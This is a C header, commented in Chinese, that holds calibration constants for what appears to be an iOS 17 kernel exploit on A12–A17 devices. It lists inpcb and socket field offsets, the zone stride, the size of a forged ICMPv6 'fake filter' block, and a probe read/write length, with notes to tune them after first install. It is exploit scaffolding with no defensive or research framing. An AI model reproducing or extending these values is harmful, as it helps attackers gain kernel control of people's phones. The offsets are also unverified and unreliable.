#ifndef SOCKLAYOUT_H
#define SOCKLAYOUT_H

/*
 * 待校准常量。第一次装机后按日志调，全部集中在这里，别散到逻辑里。
 *
 * 分支口径：iOS 17.x / A12-A17。
 * 每个值都对应一段 KVC：改错了会在对应阶段的日志里立刻暴露。
 */

/* struct inpcb 字段偏移 */
#define INPCB_OFF_LIST_NEXT     0x00    /* inp_list.le_next */
#define INPCB_OFF_LIST_PREV     0x08    /* inp_list.le_prev */
#define INPCB_OFF_GENCNT        0x18    /* inp_gencnt */
#define INPCB_OFF_SOCKET        0x30    /* inp_socket (struct socket *) */
#define INPCB_OFF_ICMP6FILTER   0x150   /* inp_depend6.inp6filters */

/* 从 struct socket 回指 inpcb */
#define SOCKET_OFF_PCB          0x20
/* struct socket -> so_u.data 队列头，用于确认 socket 归属 */
#define SOCKET_OFF_SO_U         0x38

/* 池内 inpcb 步长（同 zone 连续分配） */
#define INPCB_STRIDE            0x200

/* 伪造 filter 块的条目数 */
#define FAKE_FILTER_ENTRIES     8

/* 探针写入/读取长度 */
#define PROBE_LEN               8

#endif /* SOCKLAYOUT_H */